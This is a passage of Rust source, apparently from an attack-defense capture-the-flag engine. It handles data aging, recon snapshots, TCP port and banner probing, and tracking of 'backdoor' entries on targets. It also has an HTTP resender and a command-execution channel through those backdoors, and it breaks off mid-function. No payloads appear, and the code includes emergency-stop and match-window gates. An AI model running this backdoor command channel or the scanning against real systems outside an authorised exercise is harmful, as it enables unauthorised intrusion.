                "赛季={}，结束边界={}",
                d.season_label.as_deref().unwrap_or("(未命名)"),
                d.match_end_ms
                    .map(|e| e.to_string())
                    .unwrap_or_else(|| "(未设)".to_string())
            )
        };
        self.dataset.lock().update(|d| {
            d.state = dataset_state::ARCHIVED.to_string();
            d.record(
                "archive",
                &format!("赛后归档（{label_note}）——调度闸关闭，读面照常"),
            );
        })?;
        // 计划/调度同步停臂（批次 C——approved 凭证整体失效 + 启用调度禁用；
        // 重新开赛 = 重建计划重新批准）。
        self.plans_invalidate_all();
        Ok(self.dataset_status())
    }

    /// 归档区清场（任意态；只动 archives/ 不动工作树——调度闸不罩管理
    /// 动作）：默认按 keep_archives 保留最新 N 代，keep=0 全清。stamp 目录
    /// 名是 unix 毫秒定宽字串——字典序即时间序。
    pub fn dataset_clear(&self, keep: Option<u32>) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        let keep = keep.unwrap_or(self.dataset.lock().get().keep_archives);
        let archives = p.archives_dir();
        let Ok(rd) = std::fs::read_dir(&archives) else {
            return Ok(serde_json::json!({ "removed": 0, "kept": 0, "errors": [] }));
        };
        let mut stamps: Vec<String> = rd
            .filter_map(|e| e.ok())
            .filter(|e| e.path().is_dir())
            .filter_map(|e| e.file_name().to_str().map(|s| s.to_string()))
            .collect();
        stamps.sort();
        let total = stamps.len();
        // keep=0 = 全清（与 schema 描述/错误文案/计划口径同源）；keep ≥ 现存
        // 代数 = 零删除；其余删最旧 (total - keep) 代。
        let remove = total.saturating_sub(keep as usize);
        let mut errors: Vec<String> = Vec::new();
        let mut removed = 0usize;
        for s in stamps.iter().take(remove) {
            let path = archives.join(s);
            match fs_retry(|| std::fs::remove_dir_all(&path)) {
                Ok(()) => removed += 1,
                Err(e) => errors.push(format!("{} 删除失败: {e}", path.display())),
            }
        }
        Ok(serde_json::json!({
            "removed": removed,
            "kept": total - removed,
            "errors": errors,
        }))
    }

    // -- TTL 老化 ------------------------------------------------------------

    /// TTL 老化 sweep（engine.ttl_days 天，0=关）：按年龄回收议题（研判史
    /// 连带）+ 扫描元数据 + 缓存失效条目 + 事件尾部。单条失败 loud 留册
    /// 下轮重试（部分成果不回滚——盘上留的就是权威态）；回收计数进
    /// last_sweep 投影。archives/ 不参与 TTL（刻意归档的数据）。
    pub fn sweep_ttl(&self) -> Result<serde_json::Value, String> {
        // 数据目录缺席 = 未接线：显式拒绝（不靠各存储对假路径的读失败
        // 兜底成空操作——那只是巧合不是契约）。
        self.require_data_dir()?;
        let ttl_days = EngineConfig::load(self.require_config_dir()?)?
            .engine
            .ttl_days;
        if ttl_days == 0 {
            let v = serde_json::json!({ "at_ms": now_ms(), "enabled": false });
            *self.last_sweep.lock() = Some(v.clone());
            return Ok(v);
        }
        // BUG-20261216-005：毫秒换算溢出闸——环绕会让 cutoff 前跳（回收面
        // 扩大的数据误删方向），诚实拒不执行本轮 sweep。
        let ttl_ms = ttl_days
            .checked_mul(86_400_000)
            .ok_or_else(|| format!("engine.ttl_days 过大（毫秒换算溢出）: {ttl_days}"))?;
        let cutoff = now_ms().saturating_sub(ttl_ms);
        let mut errors: Vec<String> = Vec::new();
        // 议题出册（updated_ms 年龄锚）。部分失败不吞已出册清单：回收成功
        // 的议题研判史必须连带删（否则永久孤儿），失败条目留册下轮重试并
        // 进 errors。
        let (recycled_issues, issue_errors) = self.with_issues_mut(|s| s.remove_older_than(cutoff));
        errors.extend(issue_errors);
        // 研判史连带（议题已出册——文件删除失败注记不回滚）。
        let mut analysis_removed = 0usize;
        for issue_id in &recycled_issues {
            match self.analyses.remove_issue(issue_id) {
                Ok(()) => analysis_removed += 1,
                Err(e) => errors.push(e),
            }
        }
        // 扫描元数据（finished/started 年龄锚）。部分失败不吞成功条目。
        let scans_removed = self.scans.remove_older_than(cutoff).unwrap_or_else(|e| {
            errors.push(e);
            (0, Vec::new())
        });
        errors.extend(scans_removed.1);
        let scans_removed = scans_removed.0;
        // 缓存失效条目（meta.at_ms 年龄锚）。
        let cache_removed = self
            .cache
            .lock()
            .remove_older_than(cutoff)
            .unwrap_or_else(|e| {
                errors.push(e);
                0
            });
        // 事件尾部（ts_ms 年龄锚）。
        let events_removed = self.events.retain_after(cutoff).unwrap_or_else(|e| {
            errors.push(e);
            0
        });
        let v = serde_json::json!({
            "at_ms": now_ms(),
            "enabled": true,
            "ttl_days": ttl_days,
            "cutoff_ms": cutoff,
            "issues": recycled_issues.len(),
            "analysis": analysis_removed,
            "scans": scans_removed,
            "cache": cache_removed,
            "events": events_removed,
            "errors": errors,
        });
        *self.last_sweep.lock() = Some(v.clone());
        Ok(v)
    }

    /// 最近一次 TTL 老化投影（status 消费）。
    pub fn last_sweep_snapshot(&self) -> Option<serde_json::Value> {
        self.last_sweep.lock().clone()
    }

    // -----------------------------------------------------------------------
    // 侦察快照与服务面探测（批次 B——信息收集引擎）
    // -----------------------------------------------------------------------

    /// 侦察种子表装载（`<自有配置目录>/recon/<name>`）：缺席 = None（调用方
    /// 注记降级）；存在但损坏 = honest Err（种子表是仓库分发件，损坏属
    /// 部署事故，静默空表是陷阱面）。
    fn load_recon_seed<T: DeserializeOwned>(&self, name: &str) -> Result<Option<T>, String> {
        let cfg = self.require_config_dir()?;
        let path = cfg.join("recon").join(name);
        if !path.is_file() {
            return Ok(None);
        }
        let raw =
            std::fs::read_to_string(&path).map_err(|e| format!("侦察表读取失败 {name}: {e}"))?;
        serde_json::from_str(raw.trim_start_matches('\u{feff}'))
            .map(Some)
            .map_err(|e| format!("侦察表解析失败 {name}: {e}"))
    }

    /// 侦察面双表装载（指纹标记 + 敏感检查单）：缺席 = 空表 + 注记降级
    /// （指纹/敏感是增量情报不是硬前提）；损坏/匹配类型未知 = loud。
    fn load_recon_face_tables(
        &self,
    ) -> Result<(ReconMarkerTable, SensitiveTable, Vec<String>), String> {
        let mut notes = Vec::new();
        let markers = match self.load_recon_seed::<ReconMarkerTable>("fingerprints.json")? {
            Some(t) => {
                validate_marker_table(&t)?;
                t
            }
            None => {
                notes.push("指纹标记表缺席（recon/fingerprints.json）——指纹面空跑".to_string());
                ReconMarkerTable {
                    table_version: 0,
                    markers: Vec::new(),
                }
            }
        };
        let sensitive = match self.load_recon_seed::<SensitiveTable>("sensitive.json")? {
            Some(t) => {
                validate_sensitive_table(&t)?;
                t
            }
            None => {
                notes.push("敏感检查单缺席（recon/sensitive.json）——敏感面空跑".to_string());
                SensitiveTable {
                    table_version: 0,
                    checks: Vec::new(),
                }
            }
        };
        Ok((markers, sensitive, notes))
    }

    /// 本机结构侦察（recon_run 臂）：walk 扫描根 → file_lines diff 基料 +
    /// 指纹/敏感检查单命中 → tree_hash → 快照落盘 → 上一快照对照注记
    /// （权威 diff 走 recon_diff）。读面纪律：不受赛后闸（赛后复盘测绘
    /// 有用）；急停不闸（只读分析零 LLM 零外写——与扫描 walk 同语义）。
    pub fn recon_run(&self) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        let cfg_dir = self.require_config_dir()?;
        let config = EngineConfig::load(cfg_dir)?;
        let profile = ProfileRegistry::new(cfg_dir).resolve(None)?;
        let root = resolve_scan_root(&profile, &config)?;
        let (markers, checks, mut notes) = self.load_recon_face_tables()?;
        let mut snap = ReconSnapshot::new(&root);
        snap.notes.append(&mut notes);
        recon_walk(
            &mut snap,
            &profile,
            &config,
            &markers.markers,
            &checks.checks,
        )?;
        snap.file_lines.sort();
        snap.tree_hash = crate::model::md5_hex(snap.file_lines.join("\n").as_bytes());
        // 上一快照对照（提示面非权威——tree_hash 相等 ⇔ 无结构变化）。
        let (prevs, load_notes) = ReconStore::list(&p.recons_dir());
        for n in &load_notes {
            snap.notes.push(format!("历史快照装载注记: {n}"));
        }
        if let Some(prev) = prevs.last() {
            snap.notes.push(if prev.tree_hash == snap.tree_hash {
                format!("与上一快照 {} 树指纹一致（无结构变化）", prev.recon_id)
            } else {
                format!(
                    "与上一快照 {} 树指纹不一致（结构有变——recon_diff 看明细）",
                    prev.recon_id
                )
            });
        }
        ReconStore::save(&p.recons_dir(), &snap)?;
        Ok(snap.project())
    }

    /// 侦察快照清单（recon_list 臂——created 升序投影，无 file_lines）。
    pub fn recon_list(&self) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        let (items, notes) = ReconStore::list(&p.recons_dir());
        let items: Vec<serde_json::Value> = items.iter().map(|s| s.project()).collect();
        Ok(serde_json::json!({ "total": items.len(), "items": items, "notes": notes }))
    }

    /// 侦察快照详情（recon_get 臂；缺席诚实拒）。
    pub fn recon_get(&self, recon_id: &str) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        match ReconStore::load(&p.recons_dir(), recon_id)? {
            Some(s) => Ok(s.project()),
            None => Err(format!("侦察快照不存在: {recon_id}")),
        }
    }

    /// 快照结构 diff（recon_diff 臂）：file_lines 三集比对（added/removed/
    /// changed）；展示列表截断、总数权威。
    pub fn recon_diff(
        &self,
        recon_id: &str,
        baseline_id: &str,
    ) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        let baseline = ReconStore::load(&p.recons_dir(), baseline_id)?
            .ok_or_else(|| format!("基线快照不存在: {baseline_id}"))?;
        let recon = ReconStore::load(&p.recons_dir(), recon_id)?
            .ok_or_else(|| format!("侦察快照不存在: {recon_id}"))?;
        let d = diff_snapshots(&baseline, &recon);
        serde_json::to_value(d).map_err(|e| e.to_string())
    }

    /// 侦察数据面直读（recon_tables 臂——UI 渲染指纹表/检查单/端口族表/
    /// 双平台命令表；展示面，引擎不执行其中命令）。缺席注记降级；损坏 loud。
    pub fn recon_tables(&self) -> Result<serde_json::Value, String> {
        self.require_config_dir()?;
        let mut notes = Vec::new();
        let fingerprints = match self.load_recon_seed::<ReconMarkerTable>("fingerprints.json")? {
            Some(t) => {
                validate_marker_table(&t)?;
                Some(t)
            }
            None => {
                notes.push("指纹标记表缺席（recon/fingerprints.json）".to_string());
                None
            }
        };
        let sensitive = match self.load_recon_seed::<SensitiveTable>("sensitive.json")? {
            Some(t) => {
                validate_sensitive_table(&t)?;
                Some(t)
            }
            None => {
                notes.push("敏感检查单缺席（recon/sensitive.json）".to_string());
                None
            }
        };
        let probe_ports = match self.load_recon_seed::<ProbePortTable>("probe_ports.json")? {
            Some(t) => Some(t),
            None => {
                notes.push("端口族表缺席（recon/probe_ports.json）".to_string());
                None
            }
        };
        let commands = match self.load_recon_seed::<ReconCommandTable>("recon_commands.json")? {
            Some(t) => Some(t),
            None => {
                notes.push("探测命令表缺席（recon/recon_commands.json）".to_string());
                None
            }
        };
        Ok(serde_json::json!({
            "fingerprints": fingerprints,
            "sensitive": sensitive,
            "probe_ports": probe_ports,
            "commands": commands,
            "notes": notes,
        }))
    }

    /// 服务面探测（probe_run 臂）：远端目标逐端口 TCP connect（端口族表
    /// 缺省集或显式 ports）→ open/closed/filtered 三态 + banner 尽力抓取 →
    /// 与上一份报告基线 diff（端口集/banner 变化 = reset_suspected →
    /// key_event）。调度类动作：赛后闸罩（主动网络行为）；estop 逐 chunk
    /// 前置检查停车（已完成端口保留 + 诚实注记）；并发帽 4（共享开发机
    /// 纪律）。本机目标诚实拒（无服务面语义）；disabled/removed 拒（停
    /// 调度/终态）；IPv6/带端口 host 诚实拒（局域网 IPv4 裸主机边界）。
    pub fn probe_run(
        &self,
        target_id: Option<&str>,
        ports: Option<Vec<u16>>,
    ) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        self.ensure_match_live()?;
        // 目标解析（缺省 = 当前目标）。
        let tid = target_id
            .map(|s| s.to_string())
            .unwrap_or_else(|| self.current_target.lock().clone());
        if tid == LOCAL_TARGET_ID {
            return Err(
                "本机目标无服务面语义（探测面面向远端目标——本机走扫描/侦察面）".to_string(),
            );
        }
        let target = {
            let targets = self.targets.lock();
            let t = targets
                .by_id(&tid)
                .ok_or_else(|| format!("目标不存在: {tid}"))?
                .clone();
            if t.status == target_status::DISABLED {
                return Err(format!(
                    "目标已禁用（停调度）: {tid}——先 target_enable 再探测"
                ));
            }
            if t.status == target_status::REMOVED {
                return Err(format!("目标已移除（终态），不可探测: {tid}"));
            }
            t
        };
        let host = target.host.trim().to_string();
        if host.is_empty() {
            return Err(format!("目标 {tid} 未声明 host——补 target_add 后重试"));
        }
        if host.contains(':') {
            return Err(format!(
                "目标地址 {host} 是 IPv6/带端口形态——探测面只收裸 IPv4 主机（局域网边界）"
            ));
        }
        // 端口族表（显式 ports 时缺席可容忍——族属性回落 tcp/无 banner）。
        let table = self.load_recon_seed::<ProbePortTable>("probe_ports.json")?;
        if let Some(t) = &table {
            for f in &t.families {
                if f.service.trim().is_empty() {
                    return Err(format!("端口族表损坏：{} 行 service 为空", f.port));
                }
            }
        }
        let (grace_ms, connect_ms) = table
            .as_ref()
            .map(|t| (t.banner_grace_ms.max(1), t.connect_timeout_ms.max(1)))
            .unwrap_or((1500, 3000));
        let families: Vec<ProbeFamily> = match (&ports, &table) {
            (Some(list), _) if !list.is_empty() => {
                let mut seen = std::collections::HashSet::new();
                let mut fams = Vec::new();
                for port in list {
                    if !seen.insert(*port) {
                        continue;
                    }
                    let f = table
                        .as_ref()
                        .and_then(|t| t.families.iter().find(|f| f.port == *port));
                    fams.push(f.cloned().unwrap_or(ProbeFamily {
                        port: *port,
                        service: "tcp".to_string(),
                        default_family: false,
                        banner: false,
                    }));
                }
                fams
            }
            (Some(_), _) => {
                return Err("ports 显式传空数组——要么不传（用缺省族）要么给端口".to_string());
            }
            (None, Some(t)) => {
                let fams: Vec<ProbeFamily> = t
                    .families
                    .iter()
                    .filter(|f| f.default_family)
                    .cloned()
                    .collect();
                if fams.is_empty() {
                    return Err(
                        "端口族表无缺省族（default=true 全空）——无默认探测集，请显式给 ports"
                            .to_string(),
                    );
                }
                fams
            }
            (None, None) => {
                return Err(
                    "端口族表缺席（recon/probe_ports.json 未部署）且未显式给 ports——无默认探测集"
                        .to_string(),
                );
            }
        };
        // 主机解析（一次——IPv4 边界）。
        use std::net::ToSocketAddrs as _;
        let ip = format!("{host}:1")
            .to_socket_addrs()
            .map_err(|e| format!("目标主机解析失败 {host}: {e}"))?
            .find(|a| a.is_ipv4())
            .map(|a| a.ip())
            .ok_or_else(|| format!("目标主机 {host} 无 IPv4 地址（探测面 IPv4 边界）"))?;
        let mut report = ProbeReport::new(&tid);
        // 逐 chunk 探测（帽内并行；chunk 前置 estop 检查——停车返回已完成
        // 部分）。
        for chunk in families.chunks(PROBE_CONCURRENCY) {
            if self.estop.load(Ordering::SeqCst) {
                report
                    .notes
                    .push("急停命中——剩余端口未探测（本轮报告部分完成）".to_string());
                break;
            }
            let rows: Vec<ProbeRow> = std::thread::scope(|s| {
                let handles: Vec<_> = chunk
                    .iter()
                    .map(|f| s.spawn(move || probe_one(ip, f, connect_ms, grace_ms)))
                    .collect();
                handles
                    .into_iter()
                    .flat_map(|h| h.join().ok())
                    .collect::<Vec<_>>()
            });
            report.rows.extend(rows);
        }
        // 基线 diff（上一份报告 = 基线；首测无基线恒 false）。closed 判定
        // 只比两轮共同探测的端口（本轮未测 ≠ 关——诚实语义）。
        let baseline = ProbeStore::latest(&p.probes_dir(), &tid)?;
        if let Some(base) = &baseline {
            report.baseline_created_ms = Some(base.created_ms);
            let base_rows: std::collections::HashMap<u16, &ProbeRow> =
                base.rows.iter().map(|r| (r.port, r)).collect();
            let disp = |r: &ProbeRow| format!("{}({})", r.port, r.service);
            for r in &report.rows {
                match base_rows.get(&r.port) {
                    None => {
                        if r.status == probe_status::OPEN {
                            report.opened.push(disp(r));
                        }
                    }
                    Some(prev) => {
                        let was = prev.status == probe_status::OPEN;
                        let now = r.status == probe_status::OPEN;
                        if !was && now {
                            report.opened.push(disp(r));
                        } else if was && !now {
                            report.closed.push(disp(r));
                        } else if was && now && prev.banner != r.banner {
                            report.banner_changed.push(format!(
                                "{}: {} → {}",
                                r.port,
                                prev.banner.as_deref().unwrap_or("(无)"),
                                r.banner.as_deref().unwrap_or("(无)")
                            ));
                        }
                    }
                }
            }
            report.reset_suspected = !report.opened.is_empty()
                || !report.closed.is_empty()
                || !report.banner_changed.is_empty();
        }
        // 持久化（最新 + 史册；失败注记随返回面——盘上权威面可能缺本轮，
        // 重跑即自愈）。
        if let Err(errors) = ProbeStore::record(&p.probes_dir(), &report) {
            report.notes.extend(errors);
        }
        if report.reset_suspected {
            self.key_event(
                event_type::TARGET_RESET_SUSPECTED,
                Some(&tid),
                serde_json::json!({
                    "target_id": tid,
                    "opened": report.opened,
                    "closed": report.closed,
                    "banner_changed": report.banner_changed,
                    "report_created_ms": report.created_ms,
                }),
            );
            // 事件触发调度入队（批次 C——目标覆盖 + 冷却窗在入队口验；
            // tick 出队统一过计划闸发车）。
            self.sched_on_reset(&tid);
        }
        serde_json::to_value(&report).map_err(|e| e.to_string())
    }

    /// 服务面探测读取（probe_get 臂）：最新报告全量 + 史册摘要回溯（轮次
    /// 级 open/closed 计数——完整行史只看最新）。缺省目标 = 当前目标
    /// （本机诚实拒——探测面不涉本机）。
    pub fn probe_get(&self, target_id: Option<&str>) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        let tid = target_id
            .map(|s| s.to_string())
            .unwrap_or_else(|| self.current_target.lock().clone());
        if tid == LOCAL_TARGET_ID {
            return Err("本机目标无服务面语义（探测面面向远端目标）".to_string());
        }
        let latest = ProbeStore::latest(&p.probes_dir(), &tid)?;
        let (history, skipped) = ProbeStore::history(&p.probes_dir(), &tid);
        let history: Vec<serde_json::Value> = history
            .iter()
            .map(|r| {
                serde_json::json!({
                    "created_ms": r.created_ms,
                    "reset_suspected": r.reset_suspected,
                    "open": r.rows.iter().filter(|x| x.status == probe_status::OPEN).count(),
                    "closed": r.rows.iter().filter(|x| x.status == probe_status::CLOSED).count(),
                    "filtered": r.rows.iter().filter(|x| x.status == probe_status::FILTERED).count(),
                })
            })
            .collect();
        Ok(serde_json::json!({
            "target_id": tid,
            "latest": latest,
            "history_count": history.len(),
            "history": history,
            "history_skipped": skipped,
        }))
    }

    // -----------------------------------------------------------------------
    // 入口/后门与缴获（批次 C——入口管理 + 缴获入库 + 资产面板引擎面）
    // -----------------------------------------------------------------------

    /// 目标锚点解析（target_id 缺省 = 当前目标；目标必须在册且非 removed
    /// ——入口挂在活目标上，removed 终态不带新工作产物）。
    fn resolve_target_anchor(&self, target_id: Option<&str>) -> Result<(String, Target), String> {
        let tid = target_id
            .map(|s| s.to_string())
            .unwrap_or_else(|| self.current_target.lock().clone());
        let targets = self.targets.lock();
        let t = targets
            .by_id(&tid)
            .ok_or_else(|| format!("目标不存在: {tid}"))?
            .clone();
        if t.status == target_status::REMOVED {
            return Err(format!("目标已移除（终态）: {tid}"));
        }
        Ok((tid, t))
    }

    /// 入口名称/标题域校验（非空 + 字符帽；复用文本场惯例）。
    fn check_entry_text(field: &str, v: &str, cap: usize) -> Result<String, String> {
        let v = v.trim();
        if v.is_empty() {
            return Err(format!("{field} 不能为空"));
        }
        if v.chars().count() > cap {
            return Err(format!(
                "{field} 超帽（≤{cap} 字符，现 {}）",
                v.chars().count()
            ));
        }
        Ok(v.to_string())
    }

    /// 接入入口（entry_add 臂）：target 缺省当前目标；kind ∈ entry|backdoor；
    /// method 大写归一；headers 键值对 ≤16；探活绑定指纹落定（url+method+
    /// body_template MD5）。origin=manual（操作员/工具手工形态；judged/
    /// capture 来源走对应转换臂）。零网络零调度——不受赛后闸（赛后复盘
    /// 建入口是设计内场景）。
    #[allow(clippy::too_many_arguments)]
    pub fn entry_add(
        &self,
        target_id: Option<&str>,
        kind: &str,
        title: &str,
        url: &str,
        method: Option<&str>,
        headers: BTreeMap<String, String>,
        body_template: Option<&str>,
        trigger_template: Option<&str>,
        exec: Option<crate::model::EntryExec>,
    ) -> Result<serde_json::Value, String> {
        if !entry_kind::ALL.contains(&kind) {
            return Err(format!("未知入口形态: {kind}（允许 entry|backdoor）"));
        }
        let title = Self::check_entry_text("title", title, 128)?;
        let url = Self::check_entry_text("url", url, 512)?;
        if !url.starts_with("http://") && !url.starts_with("https://") {
            return Err(format!("url 必须是 http(s) 形态: {url}"));
        }
        if headers.len() > ENTRY_HEADERS_CAP {
            return Err(format!("headers 键数超帽（≤{ENTRY_HEADERS_CAP}）"));
        }
        if let Some(x) = &exec {
            x.validate().map_err(|e| format!("exec 声明非法: {e}"))?;
        }
        let (tid, _t) = self.resolve_target_anchor(target_id)?;
        let method = http_client::normalize_method(method.unwrap_or("GET"))?;
        let body_template = body_template.unwrap_or("").to_string();
        let probe_fp = Entry::probe_fingerprint(&url, &method, &body_template);
        let now = now_ms();
        let entry = Entry {
            schema_version: SCHEMA_VERSION,
            entry_id: new_id("ent"),
            target_id: tid,
            kind: kind.to_string(),
            title,
            url,
            method,
            headers,
            body_template,
            trigger_template: trigger_template.unwrap_or("").to_string(),
            exec,
            probe: EntryProbe::default(),
            probe_fp,
            notes: Vec::new(),
            claimed: false,
            origin: entry_origin::MANUAL.to_string(),
            origin_ref: None,
            created_ms: now,
            updated_ms: now,
        };
        let p = self.require_data_dir()?;
        EntryStore::save(&p.entries_dir(), &entry)?;
        Ok(entry.project())
    }

    /// 入口清单（entry_list 臂）：target 缺省当前目标；kind 可选过滤。
    /// 读面——不受赛后闸。headers 全量与注记史不出列表面（详情面出）。
    pub fn entry_list(
        &self,
        target_id: Option<&str>,
        kind: Option<&str>,
    ) -> Result<serde_json::Value, String> {
        if let Some(k) = kind
            && !entry_kind::ALL.contains(&k)
        {
            return Err(format!("未知入口形态: {k}（允许 entry|backdoor）"));
        }
        let (tid, _t) = self.resolve_target_anchor(target_id)?;
        let p = self.require_data_dir()?;
        let (items, notes) = EntryStore::list(&p.entries_dir());
        let items: Vec<serde_json::Value> = items
            .iter()
            .filter(|e| e.target_id == tid)
            .filter(|e| kind.is_none_or(|k| e.kind == k))
            .map(Entry::project)
            .collect();
        Ok(serde_json::json!({
            "target_id": tid,
            "count": items.len(),
            "items": items,
            "notes": notes,
        }))
    }

    /// 入口详情（entry_get 臂）：全量字段（headers/注记史在场）。
    pub fn entry_get(&self, entry_id: &str) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        let e = EntryStore::load(&p.entries_dir(), entry_id)?
            .ok_or_else(|| format!("入口不存在: {entry_id}"))?;
        serde_json::to_value(&e).map_err(|e| format!("入口投影失败: {e}"))
    }

    /// 编辑入口（entry_update 臂）：可变场 = title/url/method/headers/
    /// body_template/trigger_template/exec；探活绑定场（url/method/
    /// body_template）任一变更 → 指纹变 → 探活态重置 unknown（「入口编辑
    /// 即失效」——旧探活结论对新材料不再作数）。exec 段 = 三态：外层 None
    /// = 不动 / Some(None) = 清除 / Some(Some(声明)) = 设置（校验后落）。
    /// origin/origin_ref/entry_id/target_id 不可变（来源账与挂载锚不漂移）。
    #[allow(clippy::type_complexity, clippy::too_many_arguments)]
    pub fn entry_update(
        &self,
        entry_id: &str,
        title: Option<&str>,
        url: Option<&str>,
        method: Option<&str>,
        headers: Option<BTreeMap<String, String>>,
        body_template: Option<&str>,
        trigger_template: Option<&str>,
        exec: Option<Option<crate::model::EntryExec>>,
    ) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        let mut e = EntryStore::load(&p.entries_dir(), entry_id)?
            .ok_or_else(|| format!("入口不存在: {entry_id}"))?;
        if let Some(t) = title {
            e.title = Self::check_entry_text("title", t, 128)?;
        }
        let mut probe_bound_changed = false;
        if let Some(u) = url {
            let u = Self::check_entry_text("url", u, 512)?;
            if !u.starts_with("http://") && !u.starts_with("https://") {
                return Err(format!("url 必须是 http(s) 形态: {u}"));
            }
            if u != e.url {
                probe_bound_changed = true;
                e.url = u;
            }
        }
        if let Some(m) = method {
            let m = http_client::normalize_method(m)?;
            if m != e.method {
                probe_bound_changed = true;
                e.method = m;
            }
        }
        if let Some(h) = headers {
            if h.len() > ENTRY_HEADERS_CAP {
                return Err(format!("headers 键数超帽（≤{ENTRY_HEADERS_CAP}）"));
            }
            e.headers = h;
        }
        if let Some(b) = body_template {
            let b = b.to_string();
            if b != e.body_template {
                probe_bound_changed = true;
                e.body_template = b;
            }
        }
        if let Some(t) = trigger_template {
            e.trigger_template = t.to_string();
        }
        if let Some(x) = exec {
            match x {
                Some(decl) => {
                    decl.validate()
                        .map_err(|er| format!("exec 声明非法: {er}"))?;
                    e.exec = Some(decl);
                }
                None => e.exec = None,
            }
        }
        if probe_bound_changed {
            e.probe_fp = Entry::probe_fingerprint(&e.url, &e.method, &e.body_template);
            e.probe = EntryProbe::default(); // 编辑即失效——探活态重置 unknown
        }
        e.updated_ms = now_ms();
        EntryStore::save(&p.entries_dir(), &e)?;
        serde_json::to_value(&e).map_err(|e| format!("入口投影失败: {e}"))
    }

    /// 入口探活（entry_probe 臂）：ureq 实请求（方法/头/体来自入口字段；
    /// 重定向不跟随——看的就是这个入口自己的答案）。任何 HTTP 响应（含
    /// 4xx/5xx）= alive；传输层失败 = dead（原因入 probe.error）。estop +
    /// 赛后闸罩（主动网络行为）；写入走「指纹一致性」双检——探活请求发出
    /// 后若入口被并发编辑（指纹已变），本次结果诚实作废不落盘。
    pub fn entry_probe(&self, entry_id: &str) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        if self.estop.load(Ordering::SeqCst) {
            return Err("急停冻结中——先释放急停再探活".to_string());
        }
        // 赛后闸（探活 = 打向远端目标的主动网络行为——调度自动停罩它）。
        self.ensure_match_live()?;
        let e = EntryStore::load(&p.entries_dir(), entry_id)?
            .ok_or_else(|| format!("入口不存在: {entry_id}"))?;
        let fp = e.probe_fp.clone();
        let body = if e.body_template.is_empty() {
            None
        } else {
            Some(e.body_template.as_str())
        };
        let sent = http_client::execute(
            &e.method,
            &e.url,
            &e.headers,
            body,
            http_client::CONNECT_TIMEOUT_MS,
            http_client::TOTAL_TIMEOUT_MS,
        );
        // 双检重读：编辑窗口内指纹变了 → 结果对新材料作废（不落盘）。
        let e2 = EntryStore::load(&p.entries_dir(), entry_id)?
            .ok_or_else(|| format!("入口不存在: {entry_id}"))?;
        if e2.probe_fp != fp {
            let mut e2 = e2;
            e2.probe.error =
                Some("探活结果作废——请求在途时入口被编辑（探活绑定场已变）".to_string());
            e2.updated_ms = now_ms();
            EntryStore::save(&p.entries_dir(), &e2)?;
            return Ok(serde_json::json!({
                "entry_id": entry_id,
                "probe": e2.probe,
                "invalidated": true,
                "note": "探活结果作废——入口在探活期间被编辑，请重新探活",
            }));
        }
        let mut e2 = e2;
        match sent {
            Ok(r) => {
                e2.probe = EntryProbe {
                    status: entry_probe_status::ALIVE.to_string(),
                    http_code: Some(r.code),
                    at_ms: Some(now_ms()),
                    latency_ms: Some(r.latency_ms),
                    error: None,
                };
            }
            Err(reason) => {
                e2.probe = EntryProbe {
                    status: entry_probe_status::DEAD.to_string(),
                    http_code: None,
                    at_ms: Some(now_ms()),
                    latency_ms: None,
                    error: Some(reason),
                };
            }
        }
        e2.updated_ms = now_ms();
        EntryStore::save(&p.entries_dir(), &e2)?;
        Ok(serde_json::json!({
            "entry_id": entry_id,
            "probe": e2.probe,
            "invalidated": false,
        }))
    }

    /// 请求编辑器重发（entry_send 臂）：自由 HTTP 编辑重发——entry_id 缺省
    /// 时全部参数自理；给了 entry_id 时缺省场从入口字段预填（操作员改哪段
    /// 发哪段）。结果只回预览（状态码 + 头投影 + 体帽内预览），不落盘不改
    /// 探活态（编辑器是临时编排面，不是探活）。estop + 赛后闸罩（主动网络
    /// 行为）。
    pub fn entry_send(
        &self,
        entry_id: Option<&str>,
        method: Option<&str>,
        url: Option<&str>,
        headers: Option<BTreeMap<String, String>>,
        body: Option<&str>,
    ) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        if self.estop.load(Ordering::SeqCst) {
            return Err("急停冻结中——先释放急停再重发请求".to_string());
        }
        self.ensure_match_live()?;
        let eff_method = method.unwrap_or("GET").to_string();
        let mut eff_url = String::new();
        let mut eff_headers = BTreeMap::new();
        let mut eff_body: Option<String> = None;
        if let Some(id) = entry_id {
            let e = EntryStore::load(&p.entries_dir(), id)?
                .ok_or_else(|| format!("入口不存在: {id}"))?;
            eff_url = e.url.clone();
            eff_headers = e.headers.clone();
            eff_body = if e.body_template.is_empty() {
                None
            } else {
                Some(e.body_template.clone())
            };
        }
        if let Some(u) = url {
            eff_url = u.trim().to_string();
        }
        if let Some(h) = headers {
            eff_headers = h;
        }
        if let Some(b) = body {
            eff_body = Some(b.to_string());
        }
        if eff_url.is_empty() {
            return Err("url 不能为空（无 entry_id 预填时必须显式给）".to_string());
        }
        let r = http_client::execute(
            &eff_method,
            &eff_url,
            &eff_headers,
            eff_body.as_deref(),
            http_client::CONNECT_TIMEOUT_MS,
            http_client::TOTAL_TIMEOUT_MS,
        )?;
        // 体预览字符帽截断（rune 安全——json! 宏吃不了区间切片语法）。
        let body_preview: String = r.body.chars().take(HTTP_BODY_PREVIEW_CHARS_CAP).collect();
        Ok(serde_json::json!({
            "code": r.code,
            "headers": r.headers,
            "body": body_preview,
            "body_truncated": r.body_truncated,
            "latency_ms": r.latency_ms,
        }))
    }

    /// 单发执行循环（entry_exec 臂）：经入口执行通道发一条命令收输出。
    /// 渲染契约 = Entry.exec 声明——命令值按 encode 编码后落 place 声明的
    /// 位置（query 追加参数 / body 渲染或整替 / header 注入）；响应按
    /// out_prefix/out_suffix 双 marker 切取（缺省全 body）。estop + 赛后闸
    /// 罩（打向远端的主动网络行为）；cookies 可选——UI 终端的会话连续性
    /// 由调用方持态回传，引擎无会话状态。目标交互终端底层即本臂逐发循环。
    pub fn entry_exec(
        &self,
        entry_id: &str,
        cmd: &str,
        timeout_secs: Option<u64>,
        cookies: Option<&BTreeMap<String, String>>,
